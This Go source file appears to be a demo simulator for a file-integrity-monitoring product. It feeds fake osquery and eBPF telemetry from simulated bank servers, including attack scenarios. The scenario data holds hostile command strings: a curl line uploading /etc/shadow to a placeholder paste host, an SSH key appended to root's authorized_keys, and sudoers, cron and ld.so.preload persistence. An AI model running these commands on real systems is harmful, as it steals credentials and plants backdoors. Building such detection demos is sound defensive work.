// Copyright (c) Optimium Nexus LLC. All rights reserved.
// SENTINEL-AGENTIC-FIM — fleet simulator for demonstrations and load tests.
//
// Speaks the exact osquery TLS protocol and the realtime relay protocol, so a
// demo platform behaves like a real bank estate without deploying agents.

package main

import (
	"bytes"
	"crypto/sha256"
	"crypto/tls"
	"encoding/hex"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"log"
	"math/rand"
	"net/http"
	"regexp"
	"strings"
	"sync"
	"time"
)

var (
	server  = flag.String("server", "https://localhost:8443", "URL du serveur")
	secret  = flag.String("secret", "", "secret d'enrôlement")
	nHosts  = flag.Int("hosts", 12, "nombre d'hôtes simulés")
	attack  = flag.Bool("attack", true, "jouer des scénarios d'attaque")
	itsmTok = flag.String("itsm-token", "", "jeton ITSM (crée des changements ServiceNow de démonstration)")
	speed   = flag.Float64("speed", 1, "multiplicateur de cadence")
	history = flag.Bool("history", true, "rejouer 24 h d'historique au démarrage")
)

var client = &http.Client{Timeout: 20 * time.Second, Transport: &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}} // simulator only

func post(path string, auth string, body any, out any) error {
	b, _ := json.Marshal(body)
	req, _ := http.NewRequest("POST", *server+path, bytes.NewReader(b))
	req.Header.Set("Content-Type", "application/json")
	if auth != "" {
		req.Header.Set("Authorization", auth)
	}
	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	if resp.StatusCode >= 300 {
		return fmt.Errorf("%s: %d %s", path, resp.StatusCode, raw)
	}
	if out != nil {
		return json.Unmarshal(raw, out)
	}
	return nil
}

type host struct {
	name, platform, os, uuid string
	nodeKey, relayToken      string
	files                    map[string]string
	mu                       sync.Mutex
}

func fakeHash(s string) string { h := sha256.Sum256([]byte(s)); return hex.EncodeToString(h[:]) }

var linuxNames = []string{"srv-corebanking-01", "srv-corebanking-02", "srv-swift-gw-01", "srv-paiement-sepa-01", "srv-web-dmz-01", "srv-web-dmz-02",
	"srv-oracle-db-01", "srv-kafka-01", "srv-iam-01", "srv-hsm-proxy-01", "srv-batch-01", "srv-api-gw-01"}
var winNames = []string{"wks-salle-marches-07", "srv-ad-dc-01", "wks-conformite-03", "srv-iis-extranet-01"}

var linuxFiles = []string{"/etc/passwd", "/etc/shadow", "/etc/group", "/etc/sudoers", "/etc/ssh/sshd_config", "/etc/pam.d/sshd", "/etc/pam.d/common-auth",
	"/etc/crontab", "/etc/hosts", "/usr/bin/sudo", "/usr/bin/ssh", "/usr/sbin/sshd", "/etc/nginx/nginx.conf", "/etc/ssl/private/api.key",
	"/etc/systemd/system/corebanking.service", "/opt/bank/corebanking/conf/application.yml", "/etc/audit/auditd.conf", "/root/.ssh/authorized_keys"}

func (h *host) enroll() error {
	plat := map[string]string{"linux": "rhel", "windows": "windows"}[h.platform]
	var out struct {
		NodeKey string `json:"node_key"`
	}
	err := post("/api/v1/osquery/enroll", "", map[string]any{
		"enroll_secret": *secret, "host_identifier": h.uuid,
		"host_details": map[string]any{
			"system_info":  map[string]any{"hostname": h.name, "uuid": h.uuid, "cpu_brand": "Intel(R) Xeon(R) Gold 6338", "physical_memory": "68719476736", "hardware_model": "PowerEdge R750"},
			"os_version":   map[string]any{"platform": plat, "name": h.os, "version": map[string]string{"linux": "9.4", "windows": "10.0.20348"}[h.platform]},
			"osquery_info": map[string]any{"version": "5.25.0"},
		}}, &out)
	h.nodeKey = out.NodeKey
	if err == nil && h.platform == "linux" {
		var r struct {
			Token string `json:"token"`
		}
		if post("/api/v1/relay/enroll", "", map[string]any{"enroll_secret": *secret, "hostname": h.name, "host_identifier": h.uuid, "sensor_version": "v1.8.0"}, &r) == nil {
			h.relayToken = r.Token
			h.preflight()
		}
	}
	return err
}

// preflight reports a realistic sensor readiness (one legacy kernel in ten).
func (h *host) preflight() {
	legacy := strings.Contains(h.name, "batch")
	ck := func(id, label, st, detail, fix string) map[string]string {
		return map[string]string{"id": id, "label": label, "status": st, "detail": detail, "fix": fix}
	}
	kern, kp, btf, block, mon, blk := "5.14.0-427.13.1.el9_4.x86_64", "ok", "ok", "ok", "ok", "ok"
	checks := []map[string]string{}
	if legacy {
		kern, kp, btf, block, mon, blk = "4.18.0-80.el8.x86_64", "ok", "fail", "warn", "impossible", "impossible"
	}
	checks = append(checks,
		ck("kernel", "Version du noyau", map[bool]string{true: "fail", false: "ok"}[legacy], map[bool]string{true: kern + " : trop ancien pour le capteur eBPF", false: kern}[legacy], map[bool]string{true: "Noyau 4.19 minimum (RHEL 8.6+) ; à défaut, la surveillance repose sur osquery/auditd.", false: ""}[legacy]),
		ck("bpf", "eBPF (appel système bpf)", "ok", "CONFIG_BPF_SYSCALL=y (/boot/config-"+kern+")", ""),
		ck("kprobes", "Sondes noyau (kprobes)", kp, "CONFIG_KPROBES=y", ""),
		ck("btf", "BTF du noyau", btf, map[bool]string{true: "/sys/kernel/btf/vmlinux absent", false: "/sys/kernel/btf/vmlinux présent"}[legacy], map[bool]string{true: "Installer un noyau avec BTF ou générer le fichier (btfhub) et le passer au capteur.", false: ""}[legacy]),
		ck("tracefs", "tracefs", "ok", "/sys/kernel/tracing monté, kprobe_events disponible", ""),
		ck("hook", "Point d'accroche security_file_permission", "ok", "symbole présent", ""),
		ck("lockdown", "Verrouillage du noyau (lockdown)", "ok", "[none] integrity confidentiality", ""),
		ck("blocking", "Blocage en temps réel", block, map[bool]string{true: "ni CONFIG_BPF_KPROBE_OVERRIDE ni « bpf » dans les LSM actifs", false: "kprobe override + BPF LSM"}[legacy], map[bool]string{true: "Surveillance seule ; pour bloquer : ajouter lsm=…,bpf à la ligne de commande du noyau (CONFIG_BPF_LSM=y).", false: ""}[legacy]),
		ck("memlock", "Mémoire verrouillée (memlock)", "ok", "comptabilisation par cgroup (5.11+)", ""),
		ck("cgroup", "cgroup v2", "ok", "hiérarchie unifiée", ""),
		ck("sensor", "Capteur en fonctionnement", map[bool]string{true: "fail", false: "ok"}[legacy], "socket /var/run/sentinel-fim/sensor.sock", ""),
	)
	post("/api/v1/relay/preflight", "Bearer "+h.relayToken, map[string]any{"kernel": kern, "monitoring": mon, "blocking": blk, "checks": checks}, nil)
}

func (h *host) fileEvent(path, action, sha string, t time.Time) map[string]any {
	return map[string]any{"name": "pack/saf_fim", "hostIdentifier": h.uuid, "unixTime": t.Unix(), "action": "added",
		"columns": map[string]any{"target_path": path, "action": action, "sha256": sha, "size": "4096", "mode": "0644", "uid": "0", "time": fmt.Sprint(t.Unix())}}
}

func (h *host) procEvent(path, op, exe string, uid string, t time.Time) map[string]any {
	return map[string]any{"name": "pack/saf_fim_proc", "hostIdentifier": h.uuid, "unixTime": t.Unix(), "action": "added",
		"columns": map[string]any{"path": path, "operation": op, "executable": exe, "pid": fmt.Sprint(1000 + rand.Intn(30000)), "auid": uid, "uid": uid, "time": fmt.Sprint(t.Unix())}}
}

func (h *host) ebpf(path, bin, args string, mask int, t time.Time) map[string]any {
	return map[string]any{"time": t.UTC().Format(time.RFC3339Nano), "node_name": h.name, "process_kprobe": map[string]any{
		"process":       map[string]any{"binary": bin, "arguments": args, "pid": 1000 + rand.Intn(30000), "uid": 0, "auid": 1001},
		"parent":        map[string]any{"binary": "/usr/bin/bash"},
		"function_name": "security_file_permission", "policy_name": "sentinel-fim", "action": "KPROBE_ACTION_POST",
		"args": []any{map[string]any{"file_arg": map[string]any{"path": path, "permission": "-rw-r--r--"}}, map[string]any{"int_arg": mask}},
	}}
}

func (h *host) send(rows []map[string]any) {
	if err := post("/api/v1/osquery/log", "NodeKey "+h.nodeKey, map[string]any{"node_key": h.nodeKey, "log_type": "result", "data": rows}, nil); err != nil {
		log.Printf("%s log: %v", h.name, err)
	}
}

func (h *host) sendEBPF(evs []map[string]any) {
	if h.relayToken == "" {
		return
	}
	if err := post("/api/v1/relay/events", "Bearer "+h.relayToken, map[string]any{"events": evs}, nil); err != nil {
		log.Printf("%s relay: %v", h.name, err)
	}
}

// distributed answers baseline/drift/investigation queries.
func (h *host) distributed() {
	var rd struct {
		Queries map[string]string `json:"queries"`
	}
	if post("/api/v1/osquery/distributed/read", "NodeKey "+h.nodeKey, map[string]any{"node_key": h.nodeKey}, &rd) != nil || len(rd.Queries) == 0 {
		return
	}
	res, st := map[string]any{}, map[string]int{}
	for id, sql := range rd.Queries {
		low := strings.ToLower(sql)
		var rows []map[string]any
		switch {
		case strings.Contains(low, "join hash using"):
			// only the files the query asks for (= path or LIKE prefix)
			var want []string
			for _, m := range regexp.MustCompile(`'([^']*)'`).FindAllStringSubmatch(sql, -1) {
				if strings.HasPrefix(m[1], "/") || strings.Contains(m[1], `\`) {
					want = append(want, m[1])
				}
			}
			match := func(p string) bool {
				for _, w := range want {
					if p == w || (strings.Contains(w, "%") && strings.HasPrefix(p, strings.TrimRight(w, "%"))) {
						return true
					}
				}
				return len(want) == 0
			}
			h.mu.Lock()
			for p, sha := range h.files {
				if !match(p) {
					continue
				}
				rows = append(rows, map[string]any{"path": p, "sha256": sha, "size": "4096", "mode": "0644", "uid": "0", "gid": "0", "mtime": "1733700000"})
			}
			h.mu.Unlock()
		case strings.Contains(low, "logged_in_users"):
			rows = []map[string]any{{"user": "admin.ops", "tty": "pts/0", "host": "10.20.4.17", "time": fmt.Sprint(time.Now().Unix() - 900), "pid": "4123"}}
		case strings.Contains(low, "from file f"):
			rows = []map[string]any{{"path": "(simulé)", "size": "4096", "uid": "0", "mode": "0644", "sha256": fakeHash(time.Now().String())}}
		case strings.Contains(low, "from carves"):
			rows = []map[string]any{}
		default:
			rows = []map[string]any{{"name": "bash", "pid": "4123", "path": "/usr/bin/bash", "cmdline": "-bash"}, {"name": "sshd", "pid": "812", "path": "/usr/sbin/sshd"}}
		}
		res[id], st[id] = rows, 0
	}
	post("/api/v1/osquery/distributed/write", "NodeKey "+h.nodeKey, map[string]any{"node_key": h.nodeKey, "queries": res, "statuses": st}, nil)
}

func (h *host) touch(p string) string {
	h.mu.Lock()
	defer h.mu.Unlock()
	sha := fakeHash(p + time.Now().String())
	h.files[p] = sha
	return sha
}

func (h *host) benign(t time.Time) {
	if h.platform == "windows" {
		p := `C:\Windows\System32\Tasks\Microsoft\Windows\UpdateOrchestrator\Schedule Scan`
		h.send([]map[string]any{{"name": "pack/saf_fim", "hostIdentifier": h.uuid, "unixTime": t.Unix(), "action": "added",
			"columns": map[string]any{"path": p, "action": "FileWrite", "time": fmt.Sprint(t.Unix())}}})
		return
	}
	p := []string{"/usr/bin/sudo", "/usr/bin/ssh", "/etc/nginx/nginx.conf", "/etc/hosts", "/opt/bank/corebanking/conf/application.yml"}[rand.Intn(5)]
	exe := "/usr/bin/rpm"
	if strings.HasPrefix(p, "/etc") || strings.HasPrefix(p, "/opt") {
		exe = "/usr/bin/vi"
	}
	sha := h.touch(p)
	h.send([]map[string]any{h.fileEvent(p, "UPDATED", sha, t), h.procEvent(p, "write", exe, "1001", t)})
}

type scenario struct {
	name  string
	steps func(h *host, t time.Time)
}

var scenarios = []scenario{
	{"Porte dérobée SSH", func(h *host, t time.Time) {
		p := "/root/.ssh/authorized_keys"
		sha := h.touch(p)
		h.send([]map[string]any{h.fileEvent(p, "UPDATED", sha, t)})
		h.sendEBPF([]map[string]any{h.ebpf(p, "/usr/bin/bash", "-c echo ssh-ed25519 AAAA... >> /root/.ssh/authorized_keys", 2, t)})
	}},
	{"Rootkit ld.so.preload", func(h *host, t time.Time) {
		p := "/etc/ld.so.preload"
		sha := h.touch(p)
		h.send([]map[string]any{h.fileEvent(p, "CREATED", sha, t), h.procEvent(p, "write", "/usr/bin/python3", "0", t)})
	}},
	{"Web shell", func(h *host, t time.Time) {
		p := "/var/www/html/uploads/img.php"
		sha := h.touch(p)
		h.send([]map[string]any{h.fileEvent(p, "CREATED", sha, t), h.procEvent(p, "write", "/usr/sbin/php-fpm", "48", t)})
	}},
	{"Élévation sudo", func(h *host, t time.Time) {
		p := "/etc/sudoers.d/99-maintenance"
		sha := h.touch(p)
		h.send([]map[string]any{h.fileEvent(p, "CREATED", sha, t)})
		h.sendEBPF([]map[string]any{h.ebpf(p, "/usr/bin/tee", "/etc/sudoers.d/99-maintenance", 2, t)})
	}},
	{"Vol de /etc/shadow", func(h *host, t time.Time) {
		h.sendEBPF([]map[string]any{h.ebpf("/etc/shadow", "/usr/bin/curl", "-F f=@/etc/shadow https://paste.example", 4, t)})
	}},
	{"Persistance cron", func(h *host, t time.Time) {
		p := "/etc/cron.d/sync-tmp"
		sha := h.touch(p)
		h.send([]map[string]any{h.fileEvent(p, "CREATED", sha, t), h.procEvent(p, "write", "/usr/bin/wget", "0", t)})
	}},
	{"Clé Run Windows", func(h *host, t time.Time) {
		if h.platform != "windows" {
			return
		}
		h.send([]map[string]any{{"name": "pack/saf_registry", "hostIdentifier": h.uuid, "unixTime": t.Unix(), "action": "added",
			"columns": map[string]any{"path": `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\OneDriveUpdate`, "name": "OneDriveUpdate", "type": "REG_SZ", "data": `C:\Users\Public\odu.exe`}}})
	}},
}

func main() {
	flag.Parse()
	if *secret == "" {
		log.Fatal("--secret requis (Console → Déploiement)")
	}
	rand.Seed(time.Now().UnixNano())
	var hosts []*host
	for i := 0; i < *nHosts; i++ {
		h := &host{files: map[string]string{}}
		if i%4 == 3 {
			h.name, h.platform, h.os = winNames[(i/4)%len(winNames)], "windows", "Microsoft Windows Server 2022 Datacenter"
		} else {
			h.name, h.platform, h.os = linuxNames[i%len(linuxNames)], "linux", "Red Hat Enterprise Linux"
		}
		if i >= len(linuxNames)+len(winNames) {
			h.name = fmt.Sprintf("%s-%02d", h.name, i)
		}
		h.uuid = fakeHash(h.name)[:8] + "-sim-" + fakeHash(h.name)[8:20]
		for _, f := range linuxFiles {
			// a standardised build: identical binaries and configuration across
			// the fleet, except host-specific files and a few local deviations
			seed := h.platform + f
			if strings.Contains(f, "hostname") || strings.Contains(f, "ssh_host") || (strings.Contains(h.name, "dmz-02") && strings.Contains(f, "sshd_config")) || (strings.Contains(h.name, "batch") && strings.HasSuffix(f, "sudoers")) {
				seed = h.name + f
			}
			h.files[f] = fakeHash(seed)
		}
		if err := h.enroll(); err != nil {
			log.Fatalf("enrôlement %s : %v", h.name, err)
		}
		hosts = append(hosts, h)
	}
	log.Printf("%d hôtes simulés enrôlés", len(hosts))

	if *itsmTok != "" {
		now := time.Now().UTC()
		for _, c := range []map[string]any{
			{"number": "CHG0034871", "short_description": "Mise à jour de sécurité OpenSSH — ferme de production", "approval": "approved",
				"start_date": now.Add(-2 * time.Hour).Format("2006-01-02 15:04:05"), "end_date": now.Add(2 * time.Hour).Format("2006-01-02 15:04:05"),
				"u_fim_hosts": "srv-corebanking-*", "u_fim_paths": "/usr/bin/**,/usr/sbin/**,/etc/ssh/**", "requested_by": "j.martin", "approved_by": "CAB"},
			{"number": "CHG0034902", "short_description": "Renouvellement certificat API passerelle", "approval": "requested",
				"start_date": now.Add(20 * time.Hour).Format("2006-01-02 15:04:05"), "end_date": now.Add(22 * time.Hour).Format("2006-01-02 15:04:05"),
				"u_fim_hosts": "srv-api-gw-01", "u_fim_paths": "/etc/ssl/**", "requested_by": "s.dubois"},
		} {
			req, _ := http.NewRequest("POST", *server+"/api/itsm/servicenow", bytes.NewReader(mustJSON(c)))
			req.Header.Set("X-SAF-Token", *itsmTok)
			req.Header.Set("Content-Type", "application/json")
			if resp, err := client.Do(req); err == nil {
				resp.Body.Close()
			}
		}
	}

	if *history {
		now := time.Now()
		for i := 0; i < 160; i++ {
			h := hosts[rand.Intn(len(hosts))]
			h.benign(now.Add(-time.Duration(rand.Intn(24*60)) * time.Minute))
		}
	}

	var wg sync.WaitGroup
	for _, h := range hosts {
		wg.Add(1)
		go func(h *host) {
			defer wg.Done()
			tick := time.NewTicker(time.Duration(float64(5*time.Second) / *speed))
			cfg := time.NewTicker(60 * time.Second)
			post("/api/v1/osquery/config", "NodeKey "+h.nodeKey, map[string]any{"node_key": h.nodeKey}, nil)
			for {
				select {
				case <-tick.C:
					h.distributed()
					if rand.Float64() < 0.08 {
						h.benign(time.Now())
					}
				case <-cfg.C:
					post("/api/v1/osquery/config", "NodeKey "+h.nodeKey, map[string]any{"node_key": h.nodeKey}, nil)
				}
			}
		}(h)
	}
	if *attack {
		go func() {
			time.Sleep(time.Duration(float64(20*time.Second) / *speed))
			for {
				sc := scenarios[rand.Intn(len(scenarios))]
				h := hosts[rand.Intn(len(hosts))]
				if sc.name == "Clé Run Windows" {
					for _, x := range hosts {
						if x.platform == "windows" {
							h = x
						}
					}
				}
				log.Printf("scénario « %s » sur %s", sc.name, h.name)
				sc.steps(h, time.Now())
				time.Sleep(time.Duration(float64(time.Duration(60+rand.Intn(90))*time.Second) / *speed))
			}
		}()
	}
	wg.Wait()
}

func mustJSON(v any) []byte { b, _ := json.Marshal(v); return b }
